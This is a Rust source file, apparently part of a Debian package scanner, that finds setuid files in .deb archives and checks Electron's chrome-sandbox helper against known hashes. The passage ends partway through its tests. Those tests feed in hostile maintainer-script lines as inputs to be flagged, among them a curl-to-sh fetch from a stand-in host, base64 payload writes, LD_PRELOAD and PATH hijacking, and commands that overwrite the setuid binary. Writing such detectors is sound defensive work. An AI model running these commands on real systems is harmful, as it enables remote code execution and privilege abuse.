// SPDX-License-Identifier: GPL-3.0-or-later
//! The files a `.deb` makes setuid, from its data archive's file modes and
//! its maintainer scripts, one finding each. Electron's sandbox helper
//! (`chrome-sandbox`, in every Electron app) is told apart from the rest:
//!
//! - Verified: checks A to E pass. It's byte for byte a file Electron
//!   published. Says where it came from, never that the app is safe.
//! - Unverified: A to D pass, but it isn't in the table. Vendors may strip
//!   or rebuild it, so this isn't a warning sign.
//! - Other: anything else, a warning.
//!
//! Whatever a check can't settle fails it: the louder result.
//!
//! The table (`data/electron-sandbox.json`) is made by
//! `scripts/electron-sandbox-hashes.py` and built in; nothing here uses the
//! network, runs anything from the package or writes a file.

use crate::maint::{Files, Parsed, Script, merged};
use serde::{Deserialize, Serialize};
use sha2::{Digest, Sha256};
use std::collections::{BTreeMap, BTreeSet};
use std::io::Read;

pub const HELPER: &str = "chrome-sandbox";

// ---- the data archive -------------------------------------------------------

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum EntryKind {
    File,
    HardLink,
    Symlink,
    Dir,
    Other,
}

#[derive(Debug, Clone, PartialEq, Eq)]
pub struct Entry {
    /// Absolute.
    pub path: String,
    pub kind: EntryKind,
    pub mode: u32,
    pub uid: u64,
    pub gid: u64,
    pub user: String,
    pub group: String,
    /// A link's target.
    pub link: String,
    /// Read only for files named `chrome-sandbox`.
    pub elf: bool,
    pub sha256: Option<String>,
}

impl Entry {
    /// Who it belongs to once installed: dpkg goes by the name when there
    /// is one, then the number.
    fn owner(&self) -> String {
        if !self.user.is_empty() {
            self.user.clone()
        } else if self.uid == 0 {
            "root".into()
        } else {
            format!("user {}", self.uid)
        }
    }

    fn is_roots(&self) -> bool {
        let root = |n: &str| n.is_empty() || n == "root";
        self.uid == 0 && self.gid == 0 && root(&self.user) && root(&self.group)
    }
}

/// `./opt/x` -> `/opt/x`. `None` with a `..` in it.
fn absolute(path: &str) -> Option<String> {
    let parts: Vec<&str> = path
        .split('/')
        .filter(|p| !p.is_empty() && *p != ".")
        .collect();
    (!parts.contains(&"..")).then(|| format!("/{}", parts.join("/")))
}

fn number(field: &[u8]) -> Result<u64, String> {
    let bad = || "a number it can't read".to_string();
    if field[0] & 0x80 != 0 {
        // GNU's base 256, for what octal can't hold.
        if field[0] != 0x80 || field[1..field.len() - 8].iter().any(|b| *b != 0) {
            return Err(bad());
        }
        return Ok(field[field.len() - 8..]
            .iter()
            .fold(0, |n, b| (n << 8) | u64::from(*b)));
    }
    let text: String = field
        .iter()
        .take_while(|b| **b != 0)
        .map(|b| *b as char)
        .collect();
    let text = text.trim();
    if text.is_empty() {
        return Ok(0);
    }
    u64::from_str_radix(text, 8).map_err(|_| bad())
}

fn string(field: &[u8]) -> String {
    let end = field.iter().position(|b| *b == 0).unwrap_or(field.len());
    String::from_utf8_lossy(&field[..end]).into_owned()
}

/// Reads a package's data archive (`dpkg-deb --fsys-tarfile`) as it goes
/// by; nothing is unpacked. Only the kinds of header dpkg itself accepts:
/// anything else is an error, and nothing in the package is then taken for
/// Electron's helper.
pub fn read_tar(mut from: impl Read) -> Result<Vec<Entry>, String> {
    const BLOCK: usize = 512;
    const MOST_ENTRIES: usize = 1_000_000;
    const LONGEST_NAME: u64 = 64 * 1024;
    let io = |e: std::io::Error| e.to_string();
    let mut out = Vec::new();
    let mut long_name: Option<String> = None;
    let mut long_link: Option<String> = None;
    let mut buf = vec![0u8; 64 * 1024];
    loop {
        let mut h = [0u8; BLOCK];
        from.read_exact(&mut h).map_err(io)?;
        if h.iter().all(|b| *b == 0) {
            // The end; the rest is read so the program writing it finishes.
            std::io::copy(&mut from, &mut std::io::sink()).map_err(io)?;
            return Ok(out);
        }
        let sum: u64 = h
            .iter()
            .enumerate()
            .map(|(i, b)| u64::from(if (148..156).contains(&i) { b' ' } else { *b }))
            .sum();
        if number(&h[148..156])? != sum {
            return Err("a damaged header".into());
        }
        let size = number(&h[124..136])?;
        let kind = h[156];
        if matches!(kind, b'L' | b'K') {
            if size > LONGEST_NAME {
                return Err("a name too long to read".into());
            }
            let mut text = vec![0u8; (size as usize).div_ceil(BLOCK) * BLOCK];
            from.read_exact(&mut text).map_err(io)?;
            let text = string(&text[..size as usize]);
            if kind == b'L' {
                long_name = Some(text);
            } else {
                long_link = Some(text);
            }
            continue;
        }
        let name = long_name.take().unwrap_or_else(|| {
            let name = string(&h[..100]);
            let prefix = string(&h[345..500]);
            if &h[257..263] == b"ustar\0" && !prefix.is_empty() {
                format!("{prefix}/{name}")
            } else {
                name
            }
        });
        let link = long_link.take().unwrap_or_else(|| string(&h[157..257]));
        let kind = match kind {
            0 | b'0' if name.ends_with('/') => EntryKind::Dir,
            0 | b'0' | b'7' => EntryKind::File,
            b'1' => EntryKind::HardLink,
            b'2' => EntryKind::Symlink,
            b'5' => EntryKind::Dir,
            b'3' | b'4' | b'6' => EntryKind::Other,
            _ => return Err("a kind of entry it can't read".into()),
        };
        if kind != EntryKind::File && size != 0 {
            return Err("an entry it can't read".into());
        }
        let path = absolute(&name).ok_or("a path that leaves its folder")?;
        let mut entry = Entry {
            kind,
            mode: number(&h[100..108])? as u32,
            uid: number(&h[108..116])?,
            gid: number(&h[116..124])?,
            user: string(&h[265..297]),
            group: string(&h[297..329]),
            link,
            elf: false,
            sha256: None,
            path,
        };
        let mut left = if kind == EntryKind::File { size } else { 0 };
        let hashed = kind == EntryKind::File && entry.path.ends_with(&format!("/{HELPER}"));
        let mut sha = Sha256::new();
        let mut at_start = true;
        while left > 0 {
            let n = left.min(buf.len() as u64) as usize;
            from.read_exact(&mut buf[..n]).map_err(io)?;
            if hashed {
                if at_start {
                    entry.elf = buf[..n].starts_with(b"\x7fELF");
                }
                sha.update(&buf[..n]);
            }
            at_start = false;
            left -= n as u64;
        }
        if hashed {
            entry.sha256 = Some(sha.finalize().iter().map(|b| format!("{b:02x}")).collect());
        }
        if kind == EntryKind::File {
            let pad = (BLOCK - (size % BLOCK as u64) as usize) % BLOCK;
            from.read_exact(&mut buf[..pad]).map_err(io)?;
        }
        out.push(entry);
        if out.len() > MOST_ENTRIES {
            return Err("too many files".into());
        }
    }
}

// ---- Electron's own files ---------------------------------------------------

#[derive(Debug, Clone, Default, PartialEq, Eq, Deserialize)]
pub struct Table {
    schema: u32,
    binaries: Vec<Binary>,
}

#[derive(Debug, Clone, PartialEq, Eq, Deserialize)]
struct Binary {
    sha256: String,
    /// Electron's names: x64, arm64, armv7l, ia32.
    arch: String,
    versions: Vec<String>,
}

impl Table {
    /// A table that can't be read knows no file.
    pub fn parse(json: &str) -> Table {
        serde_json::from_str::<Table>(json)
            .ok()
            .filter(|t| t.schema == 1)
            .unwrap_or_default()
    }

    /// The one built in.
    pub fn built_in() -> &'static Table {
        static TABLE: std::sync::OnceLock<Table> = std::sync::OnceLock::new();
        TABLE.get_or_init(|| Table::parse(include_str!("../data/electron-sandbox.json")))
    }

    /// The Electron versions that shipped this file for a Debian
    /// architecture, oldest first.
    fn versions(&self, sha256: &str, debian_arch: &str) -> Option<&[String]> {
        let arch = match debian_arch {
            "amd64" => "x64",
            "arm64" => "arm64",
            "armhf" => "armv7l",
            "i386" => "ia32",
            _ => return None,
        };
        self.binaries
            .iter()
            .find(|b| b.arch == arch && b.sha256.eq_ignore_ascii_case(sha256))
            .map(|b| b.versions.as_slice())
            .filter(|v| !v.is_empty())
    }
}

// ---- findings ---------------------------------------------------------------

#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub enum Verdict {
    /// Electron's own, with the versions that have it.
    Verified(Vec<String>),
    Unverified,
    Other,
}

#[derive(Debug, Clone, PartialEq, Eq)]
pub struct Finding {
    /// Its path, or as the script writes it.
    pub path: String,
    pub owner: String,
    pub verdict: Verdict,
    /// What shows it: the file's mode, script lines, and for a file with
    /// the helper's name why it isn't taken for it.
    pub evidence: Vec<String>,
}

/// A package's text on screen: no line breaks, no characters that reorder
/// what's around them.
fn shown(s: &str) -> String {
    s.chars()
        .map(|c| {
            if c.is_control() || matches!(c, '\u{200e}' | '\u{200f}' | '\u{202a}'..='\u{202e}' | '\u{2066}'..='\u{2069}')
            {
                '\u{fffd}'
            } else {
                c
            }
        })
        .take(400)
        .collect()
}

impl Finding {
    pub fn text(&self) -> String {
        let path = shown(&self.path);
        match &self.verdict {
            Verdict::Verified(v) => {
                let which = match v.as_slice() {
                    [rest @ .., last] if rest.len() > 2 => {
                        format!("{last} and {} other versions", rest.len())
                    }
                    [rest @ .., last] if !rest.is_empty() => {
                        format!("{} and {last}", rest.join(", "))
                    }
                    all => all.concat(),
                };
                format!("Standard Electron sandbox helper (matches Electron {which}).")
            }
            Verdict::Unverified => format!(
                "Looks like Electron's sandbox helper, but the file doesn't match a known Electron release. It starts with root privileges: {path}"
            ),
            Verdict::Other => format!(
                "Installs a program that starts with {} privileges no matter who runs it: {path}",
                shown(&self.owner)
            ),
        }
    }
}

/// What `find` reads, all of it from the package.
pub struct Package<'a> {
    /// The data archive, or why it couldn't be read.
    pub archive: Result<&'a [Entry], &'a str>,
    /// The setuid files in `dpkg-deb --contents`, for when it couldn't.
    pub listed: &'a [String],
    pub scripts: &'a [Script],
    /// Debian's name (`amd64`).
    pub arch: &'a str,
}

struct ReadScript<'a> {
    script: &'a Script,
    /// Why it can't be followed.
    parsed: Result<Parsed, String>,
}

impl ReadScript<'_> {
    fn line(&self, n: usize) -> String {
        let l = self.script.text.lines().nth(n.saturating_sub(1));
        format!("{}: {}", self.script.name, l.unwrap_or_default().trim())
    }
}

/// Every `chmod` with a setuid number in a line's text, wherever it is
/// (inside quotes too): what follows the mode. For scripts that can't be
/// read as shell, and commands inside something else.
pub fn chmods_in_line(line: &str) -> Vec<String> {
    let mut out = Vec::new();
    for (at, _) in line.match_indices("chmod") {
        let mut rest = &line[at + 5..];
        loop {
            rest = rest.trim_start();
            let (w, after) = rest.split_at(rest.find(char::is_whitespace).unwrap_or(rest.len()));
            rest = after;
            if w.starts_with('-') {
                continue;
            }
            let mode = w.trim_matches(['\'', '"']);
            if u32::from_str_radix(mode, 8).is_ok_and(|m| m & 0o4000 != 0) {
                let end = ["||", "&&", ";"]
                    .iter()
                    .filter_map(|s| rest.find(s))
                    .min()
                    .unwrap_or(rest.len());
                let path = rest[..end].trim().trim_matches(['\'', '"']);
                out.push(if path.is_empty() { line } else { path }.to_string());
            }
            break;
        }
    }
    out
}

#[derive(Default)]
struct Seen {
    evidence: Vec<String>,
    /// The archive has it setuid.
    in_archive: bool,
    /// The archive has it at exactly 4755.
    archive_4755: bool,
    /// Every script `chmod` of it is plain (check A).
    unclear: Option<String>,
    by_script: bool,
}

/// Every file the package makes setuid, one finding each.
pub fn find(package: &Package, table: &Table) -> Vec<Finding> {
    let entries = package.archive.unwrap_or_default();
    let mut seen: BTreeMap<String, Seen> = BTreeMap::new();
    for e in entries {
        if e.mode & 0o4000 != 0 && matches!(e.kind, EntryKind::File | EntryKind::HardLink) {
            let s = seen.entry(e.path.clone()).or_default();
            s.in_archive = true;
            s.archive_4755 = e.mode & 0o7777 == 0o4755;
            s.evidence.push(format!(
                "in the package: {} (mode {:o})",
                shown(&e.path),
                e.mode & 0o7777
            ));
        }
    }
    if package.archive.is_err() {
        for p in package.listed {
            let p = format!("/{}", p.trim_start_matches('/'));
            let s = seen.entry(p.clone()).or_default();
            s.in_archive = true;
            s.evidence.push(format!("in the package: {}", shown(&p)));
        }
    }

    let links: BTreeMap<String, String> = entries
        .iter()
        .filter(|e| e.kind == EntryKind::Symlink)
        .map(|e| (e.path.clone(), e.link.clone()))
        .collect();
    let paths: BTreeSet<String> = entries.iter().map(|e| e.path.clone()).collect();
    let files = Files {
        links: &links,
        paths: &paths,
    };

    let scripts: Vec<ReadScript> = package
        .scripts
        .iter()
        .map(|s| ReadScript {
            script: s,
            parsed: if !s.whole {
                Err("Gimbal couldn't read all of it".into())
            } else if !is_shell(&s.text) {
                Err("it isn't a shell script".into())
            } else {
                Parsed::read(&s.text).map_err(|e| format!("it has {e}"))
            },
        })
        .collect();
    for r in &scripts {
        // How many were read on each line.
        let mut covered: BTreeMap<usize, usize> = BTreeMap::new();
        for c in r.parsed.iter().flat_map(Parsed::setuid_chmods) {
            for n in c.lines.0..=c.lines.1 {
                *covered.entry(n).or_default() += 1;
            }
            // The same file under the package's name for it (`/lib/x` is
            // `/usr/lib/x`).
            let path = c.path.as_deref().filter(|p| p.starts_with('/')).map(|p| {
                let real = files.resolve(p);
                paths
                    .iter()
                    .find(|q| real.is_some() && files.resolve(q) == real)
                    .cloned()
                    .or_else(|| absolute(p))
                    .unwrap_or_else(|| p.to_string())
            });
            let s = seen.entry(path.unwrap_or(c.raw)).or_default();
            s.by_script = true;
            s.evidence.push(shown(&r.line(c.lines.0)));
            if !c.plain {
                s.unclear.get_or_insert(
                    "its script's chmod isn't mode 4755 on one fixed path".to_string(),
                );
            }
        }
        for (n, l) in r.script.text.lines().enumerate() {
            let l = l.trim();
            if l.starts_with('#') {
                continue;
            }
            let there = chmods_in_line(l);
            if there.len() <= covered.get(&(n + 1)).copied().unwrap_or_default() {
                continue;
            }
            for p in there {
                let s = seen.entry(p).or_default();
                s.by_script = true;
                s.unclear
                    .get_or_insert("Gimbal can't follow its script".to_string());
                s.evidence.push(shown(&r.line(n + 1)));
            }
        }
    }

    seen.into_iter()
        .map(|(path, s)| {
            let owner = entries
                .iter()
                .find(|e| e.path == path)
                .map_or("root".into(), Entry::owner);
            let mut evidence = s.evidence.clone();
            evidence.dedup();
            let verdict = match electrons(&path, &s, package, &files, &scripts) {
                Ok(sha) => match table.versions(&sha, package.arch) {
                    Some(v) => Verdict::Verified(v.to_vec()),
                    None => Verdict::Unverified,
                },
                Err(why) => {
                    if path.ends_with(HELPER) {
                        evidence.truncate(4);
                        evidence.push(format!("not taken for Electron's own helper: {why}"));
                    }
                    Verdict::Other
                }
            };
            Finding {
                path,
                owner,
                verdict,
                evidence,
            }
        })
        .collect()
}

fn is_shell(text: &str) -> bool {
    let first = text.lines().next().unwrap_or_default();
    let Some(program) = first.strip_prefix("#!") else {
        return false;
    };
    let words: Vec<&str> = program.split_whitespace().collect();
    let name = match words.as_slice() {
        ["/usr/bin/env", name, ..] => name,
        [path, ..] => path,
        [] => return false,
    };
    matches!(name.rsplit('/').next(), Some("sh" | "bash" | "dash"))
}

/// Checks A to D: the file's SHA-256, or which check failed.
fn electrons(
    path: &str,
    seen: &Seen,
    package: &Package,
    files: &Files,
    scripts: &[ReadScript],
) -> Result<String, String> {
    let entries = package
        .archive
        .map_err(|e| format!("the package's files couldn't be read ({e})"))?;

    // B. The file.
    let folder = path
        .strip_suffix(HELPER)
        .and_then(|f| f.strip_suffix('/'))
        .ok_or("it has another name")?;
    // Compared by where they end up: `/lib/x` and `/usr/lib/x` are one file
    // once installed, and the later one wins.
    let lost = "Gimbal can't tell where it goes";
    let home = files.place(path).ok_or(lost)?;
    let placed: Vec<(&Entry, String)> = entries
        .iter()
        .map(|e| files.place(&e.path).map(|p| (e, p)))
        .collect::<Option<_>>()
        .ok_or("Gimbal can't tell where the package's files go")?;
    let same: Vec<&Entry> = placed
        .iter()
        .filter(|(_, p)| *p == home)
        .map(|(e, _)| *e)
        .collect();
    let [file] = same.as_slice() else {
        return Err(if same.is_empty() {
            "the package has no such file".into()
        } else {
            "the package has that file twice".into()
        });
    };
    if file.kind != EntryKind::File {
        return Err("it's a link, not a file".into());
    }
    if !file.elf {
        return Err("it isn't a Linux program".into());
    }
    if !file.is_roots() {
        return Err("it doesn't belong to root".into());
    }
    if entries
        .iter()
        .filter(|e| e.kind == EntryKind::HardLink)
        .any(|e| absolute(&e.link).is_none_or(|l| files.place(&l).is_none_or(|p| p == home)))
    {
        return Err("the package gives it a second name".into());
    }
    // As it's written too: a link above it isn't in `home`, which is past it.
    let written = merged(path);
    let above = |p: &str, of: &str| p == "/" || of.starts_with(&format!("{p}/"));
    for (e, p) in &placed {
        if !above(p, &home) && !above(&merged(&e.path), &written) {
            continue;
        }
        if e.kind != EntryKind::Dir {
            return Err("a folder above it is a link".into());
        }
        if e.mode & 0o022 != 0 || !e.is_roots() {
            return Err("others than root can change a folder above it".into());
        }
    }

    // A. How it's made setuid.
    if let Some(why) = &seen.unclear {
        return Err(why.clone());
    }
    if seen.in_archive && !seen.archive_4755 {
        return Err("its mode isn't 4755".into());
    }
    if !seen.in_archive && !seen.by_script {
        return Err("it isn't clear how it's made setuid".into());
    }

    // D. An Electron app around it.
    let has = |name: &str| {
        entries
            .iter()
            .any(|e| e.kind == EntryKind::File && e.path == format!("{folder}/{name}"))
    };
    let app = format!("{folder}/resources/app/");
    if !has("icudtl.dat")
        || !has("chrome_100_percent.pak")
        || !(has("resources/app.asar") || entries.iter().any(|e| e.path.starts_with(&app)))
    {
        return Err("Electron's other files aren't beside it".into());
    }

    // C. Nothing changes it.
    let real = files.resolve(path).ok_or(lost)?;
    for r in scripts {
        let p = r
            .parsed
            .as_ref()
            .map_err(|e| format!("Gimbal can't follow {}: {e}", r.script.name))?;
        let removing = matches!(r.script.name.as_str(), "prerm" | "postrm");
        if let Some((line, why)) = p.disturbs(&real, removing, files) {
            return Err(format!("{why} ({})", shown(&r.line(line))));
        }
    }
    file.sha256
        .clone()
        .ok_or_else(|| "it couldn't be read".to_string())
}

#[cfg(test)]
mod tests {
    use super::*;

    const PATH: &str = "/opt/My App/chrome-sandbox";

    fn entry(path: &str, kind: EntryKind, mode: u32) -> Entry {
        Entry {
            path: path.into(),
            kind,
            mode,
            uid: 0,
            gid: 0,
            user: "root".into(),
            group: "root".into(),
            link: String::new(),
            elf: false,
            sha256: None,
        }
    }

    fn app() -> Vec<Entry> {
        let mut all = vec![
            entry("/", EntryKind::Dir, 0o755),
            entry("/opt", EntryKind::Dir, 0o755),
            entry("/opt/My App", EntryKind::Dir, 0o755),
            entry("/opt/My App/resources", EntryKind::Dir, 0o755),
        ];
        for f in [
            "icudtl.dat",
            "chrome_100_percent.pak",
            "resources/app.asar",
            "my-app",
        ] {
            all.push(entry(&format!("/opt/My App/{f}"), EntryKind::File, 0o644));
        }
        let mut helper = entry(PATH, EntryKind::File, 0o755);
        helper.elf = true;
        helper.sha256 = Some("ab".into());
        all.push(helper);
        all
    }

    fn judge(entries: &[Entry], scripts: &[(&str, &str)]) -> Vec<Finding> {
        let scripts: Vec<Script> = scripts
            .iter()
            .map(|(name, text)| Script {
                name: name.to_string(),
                text: format!("#!/bin/sh\n{text}\n"),
                whole: true,
            })
            .collect();
        let table = Table::parse(
            r#"{"schema":1,"binaries":[{"sha256":"ab","arch":"x64","versions":["40.1.0","40.2.0"]}]}"#,
        );
        find(
            &Package {
                archive: Ok(entries),
                listed: &[],
                scripts: &scripts,
                arch: "amd64",
            },
            &table,
        )
    }

    /// The helper's verdict with a line before its chmod.
    fn with(line: &str) -> Finding {
        let text = format!("{line}\nchmod 4755 '{PATH}' || true");
        let all = judge(&app(), &[("postinst", &text)]);
        all.iter()
            .find(|f| f.path == PATH)
            .unwrap_or_else(|| panic!("{line}: {all:?}"))
            .clone()
    }

    fn verified(f: &Finding) -> bool {
        matches!(f.verdict, Verdict::Verified(_))
    }

    #[test]
    fn ordinary_script_lines_keep_it_verified() {
        for l in [
            "",
            "set -e",
            "ln -sf '/opt/My App/my-app' /usr/bin/my-app",
            "update-alternatives --install /usr/bin/my-app my-app '/opt/My App/my-app' 100 || true",
            "A='/opt/My App/resources/apparmor-profile'\nB=/etc/apparmor.d/my-app\ncp -f \"$A\" \"$B\"",
            "R=\"${DPKG_ROOT:-}\"\nK=\"$R/usr/share/keyrings/x.asc\"\nrm -f \"$K\"\ncat > \"$K\" <<'END'\n$(not run) eval 'x\nEND\nchmod 0644 \"$K\"",
            "for d in /usr/share/icons/Yaru*; do for s in 16x16 24x24; do m=\"$d/$s/mimetypes\"\nfor i in \"$d\"/a-*.png; do ln -sf \"$i\" \"$m/$(basename \"$i\")\"; done; done; done",
            "case \"$1\" in\n configure|reconfigure) ldconfig ;;\n *) ;;\nesac",
            "f() { [ -f \"$1\" ] && grep -q x \"$1\"; }\nif f /etc/x; then echo y >&2; fi",
            "R=\"${DPKG_ROOT:-}\"\nN=my-app\nD=\"$R/etc/apparmor.d\"\nP=\"$D/$N\"\nf() {\n rm -f \"$P\"\n}\nif true; then f; rm -f \"$P\"; fi",
            "ln -s ../lib/my-app/bin/x /usr/bin/x",
            "v=$(sed -n 's/^A=\\(.*\\)/\\1/p' /etc/x | tail -n1 | tr -d ' ')",
        ] {
            let f = with(l);
            assert!(verified(&f), "{l}: {f:?}");
        }
    }

    #[test]
    fn whatever_changes_it_or_cant_be_followed_is_a_warning() {
        for l in [
            // It, its folder, or the folder above.
            "cp /tmp/x '/opt/My App/chrome-sandbox'",
            "cp /tmp/chrome-sandbox '/opt/My App/'",
            "cp /tmp/chrome-sandbox '/opt/My App'",
            "cp -t'/opt/My App' /tmp/x",
            "install --target-directory='/opt/My App' /tmp/x",
            "echo x > \"/opt/My App/chrome-sandbox\"",
            "cat /tmp/x >'/opt/My App/chrome-sandbox'",
            "echo x | tee '/opt/My App/chrome-sandbox'",
            "mv '/opt/My App' /opt/Old",
            "ln -sf /tmp/x '/opt/My App/chrome-sandbox'",
            "ln '/opt/My App/chrome-sandbox' /usr/bin/x",
            "rm -f '/opt/My App/chrome-sandbox'",
            "chown me '/opt/My App/chrome-sandbox'",
            "chown -R me:me /opt",
            "chmod 777 '/opt/My App'",
            "chmod -R a+rwX /opt",
            "chmod g+w '/opt/My App/chrome-sandbox'",
            "chmod 6755 '/opt/My App/chrome-sandbox'",
            // Through variables, globs, links and other ways to write it.
            "D='/opt/My App'\ncp /tmp/x \"$D/chrome-sandbox\"",
            "if false; then D=/tmp/; fi\ncp /tmp/x \"${D}/opt/My App/chrome-sandbox\"",
            "D=/tmp\nD=/opt\ncp /tmp/x \"$D/My App/chrome-sandbox\"",
            // Set too late, maybe, for one command, elsewhere, or undone.
            "cp /tmp/x \"${D}opt/My App/chrome-sandbox\"\nD=/tmp/",
            "false && D=/tmp/\ncp /tmp/x \"${D}opt/My App/chrome-sandbox\"",
            "D=/tmp/ true\ncp /tmp/x \"${D}opt/My App/chrome-sandbox\"",
            "D=/tmp/ | true\ncp /tmp/x \"${D}opt/My App/chrome-sandbox\"",
            "(D=/tmp/)\ncp /tmp/x \"${D}opt/My App/chrome-sandbox\"",
            "x=$(D=/tmp/)\ncp /tmp/x \"${D}opt/My App/chrome-sandbox\"",
            "f() { D=/tmp/; }\ncp /tmp/x \"${D}opt/My App/chrome-sandbox\"",
            "D=/tmp/\nunset D\ncp /tmp/x \"${D}opt/My App/chrome-sandbox\"",
            "for D in $X; do :; done\ncp /tmp/x \"${D}opt/My App/chrome-sandbox\"",
            "case $1 in a) D=/tmp/ ;; *) cp /tmp/x \"${D}opt/My App/chrome-sandbox\" ;; esac",
            "if x; then D=/tmp/; else cp /tmp/x \"${D}opt/My App/chrome-sandbox\"; fi",
            "cp -t /usr/share/z /tmp/new/*",
            "cp /tmp/x \"$1\"",
            "cp /tmp/x /opt/*/chrome-sandbox",
            "cp /tmp/x /opt/My?App/chrome-sandbox",
            "cp /tmp/x /usr/../opt/'My App'/chrome-sandbox",
            "cp /tmp/x /proc/self/root/opt/x",
            "cp /tmp/x opt/'My App'/chrome-sandbox",
            "cd '/opt/My App'\ncp /tmp/x y",
            "cp /tmp/x \\\n '/opt/My App/chrome-sandbox'",
            "cp /tmp/x /opt/My\\ App/chrome-sandbox",
            "ln -s '/opt/My App' /usr/share/z",
            "ln -s '../../opt/My App' /usr/share/z",
            "cp /tmp/chrome-sandbox /usr/share/z",
            "cp /tmp/new/* /usr/share/z/",
            "f() { cp /tmp/x '/opt/My App/chrome-sandbox'; }\nf",
            "x=$(cp /tmp/x '/opt/My App/chrome-sandbox')",
            "x=\"`cp /tmp/x '/opt/My App/chrome-sandbox'`\"",
            "[ -n \"$(cp /tmp/x '/opt/My App/chrome-sandbox')\" ]",
            "case x in $(cp /tmp/x '/opt/My App/chrome-sandbox')) ;; esac",
            // Code that isn't in the script.
            "eval \"$X\"",
            "sh -c 'true'",
            "curl -s https://x.example/a | sh",
            "echo eA== | base64 -d > /tmp/x",
            ". /tmp/x",
            "python3 -c 1",
            "'/opt/My App/my-app' --setup",
            "\"$C\" x",
            "trap 'x' EXIT",
            "alias cat=cp",
            "PATH=/opt/x:$PATH",
            "export LD_PRELOAD=/opt/x.so",
            "hash -p /tmp/x cat",
            "find / -name chrome-sandbox -exec cp /tmp/x {} +",
            "find / -name x \"$(echo -delete)\"",
            "sed -i s/a/b/ '/opt/My App/chrome-sandbox'",
            "sed 'w /opt/My App/chrome-sandbox' /tmp/x",
            "awk '{ print > \"/opt/My App/chrome-sandbox\" }' /tmp/x",
            "cat <<E\n$(cp /tmp/x y)\nE",
            "dpkg-divert --add '/opt/My App/chrome-sandbox'",
            "echo 'unfinished",
        ] {
            let f = with(l);
            assert_eq!(f.verdict, Verdict::Other, "{l}: {f:?}");
            assert!(
                f.evidence.last().unwrap().contains("not taken for"),
                "{f:?}"
            );
        }
    }

    #[test]
    fn the_file_and_what_is_around_it_must_be_right() {
        let line = format!("chmod 4755 '{PATH}'");
        let verdict = |change: &dyn Fn(&mut Vec<Entry>)| {
            let mut all = app();
            change(&mut all);
            let f = judge(&all, &[("postinst", &line)]);
            assert_eq!(f.len(), 1, "{f:?}");
            f[0].clone()
        };
        fn it<'a>(all: &'a mut [Entry], path: &str) -> &'a mut Entry {
            all.iter_mut().find(|e| e.path == path).unwrap()
        }
        assert!(verified(&verdict(&|_| {})));
        assert!(verified(&verdict(&|a| it(a, PATH).mode = 0o4755)));
        type Change<'a> = &'a dyn Fn(&mut Vec<Entry>);
        let bad: &[Change] = &[
            &|a| it(a, PATH).elf = false,
            &|a| it(a, PATH).kind = EntryKind::Symlink,
            &|a| it(a, PATH).mode = 0o4777,
            &|a| it(a, PATH).uid = 1000,
            &|a| it(a, PATH).gid = 1000,
            &|a| it(a, PATH).user = "daemon".into(),
            &|a| it(a, "/opt/My App").mode = 0o775,
            &|a| it(a, "/opt").kind = EntryKind::Symlink,
            &|a| it(a, "/opt").uid = 1000,
            &|a| a.retain(|e| e.path != PATH),
            &|a| a.push(it(&mut a.clone(), PATH).clone()),
            &|a| a.retain(|e| !e.path.ends_with("icudtl.dat")),
            &|a| a.retain(|e| !e.path.ends_with("app.asar")),
            &|a| {
                let mut e = entry("/usr/bin/x", EntryKind::HardLink, 0o755);
                e.link = "./opt/My App/chrome-sandbox".into();
                a.push(e);
            },
            // Its own `chown`-like program under an ordinary name.
            &|a| a.push(entry("/usr/bin/chmod", EntryKind::File, 0o755)),
        ];
        for (n, b) in bad.iter().enumerate() {
            let f = verdict(b);
            assert_eq!(f.verdict, Verdict::Other, "{n}: {f:?}");
        }
        let f = verdict(&|a| it(a, PATH).user = "daemon".into());
        assert_eq!(
            f.text(),
            format!(
                "Installs a program that starts with daemon privileges no matter who runs it: {PATH}"
            )
        );
        // resources/app/ does as well as app.asar.
        assert!(verified(&verdict(&|a| {
            a.retain(|e| !e.path.ends_with("app.asar"));
            a.push(entry(
                "/opt/My App/resources/app/main.js",
                EntryKind::File,
                0o644,
            ));
        })));
        // A link in the package that leads to its folder.
        let mut all = app();
        let mut l = entry("/usr/share/z", EntryKind::Symlink, 0o777);
        l.link = "../../opt/My App".into();
        all.push(l);
        let text = format!("cp /tmp/x /usr/share/z/chrome-sandbox\n{line}");
        assert_eq!(
            judge(&all, &[("postinst", &text)])[0].verdict,
            Verdict::Other
        );
    }

    /// `/lib` is `/usr/lib` once installed, and a link in the package can
    /// give a folder a second name too.
    #[test]
    fn a_folder_under_two_names_is_one_folder() {
        // The app in `folder`, with everything above it.
        let app_in = |folder: &str| {
            let mut all = vec![entry("/", EntryKind::Dir, 0o755)];
            for (n, _) in folder.match_indices('/').skip(1) {
                all.push(entry(&folder[..n], EntryKind::Dir, 0o755));
            }
            for mut e in app() {
                if let Some(rest) = e.path.strip_prefix("/opt/My App") {
                    e.path = format!("{folder}{rest}");
                    all.push(e);
                }
            }
            all
        };
        let fake = |path: &str| {
            let mut e = entry(path, EntryKind::File, 0o755);
            e.elf = true;
            e.sha256 = Some("cd".into());
            e
        };
        let judged = |all: &[Entry], path: &str| {
            let f = judge(all, &[("postinst", &format!("chmod 4755 {path}"))]);
            assert!(!f.is_empty());
            f
        };
        const LIB: &str = "/lib/App/chrome-sandbox";
        const USR: &str = "/usr/lib/App/chrome-sandbox";
        for (folder, other) in [("/lib/App", USR), ("/usr/lib/App", LIB)] {
            for path in [LIB, USR] {
                // One file, whichever name the script uses.
                let mut all = app_in(folder);
                let f = judged(&all, path);
                assert!(f.len() == 1 && verified(&f[0]), "{folder} {path}: {f:?}");
                // Another file at its second name, before it or after it.
                all.push(fake(other));
                for _ in 0..2 {
                    let f = judged(&all, path);
                    assert!(!f.iter().any(verified), "{folder} {path}: {f:?}");
                    all.reverse();
                }
            }
            // Its folder's second name lets others in.
            let mut all = app_in(folder);
            let second = other.strip_suffix("/chrome-sandbox").unwrap();
            all.push(entry(second, EntryKind::Dir, 0o777));
            assert!(!judged(&all, LIB).iter().any(verified), "{folder}");
            // A second name for the file, by its folder's second name.
            let mut all = app_in(folder);
            let mut l = entry("/usr/bin/x", EntryKind::HardLink, 0o755);
            l.link = format!(".{other}");
            all.push(l);
            assert!(!judged(&all, LIB).iter().any(verified), "{folder}");
        }
        // The same through a link in the package.
        let mut all = app();
        let mut l = entry("/opt/Other", EntryKind::Symlink, 0o777);
        l.link = "My App".into();
        all.push(l);
        let line = format!("'{PATH}'");
        assert!(verified(&judged(&all, &line)[0]));
        all.push(fake("/opt/Other/chrome-sandbox"));
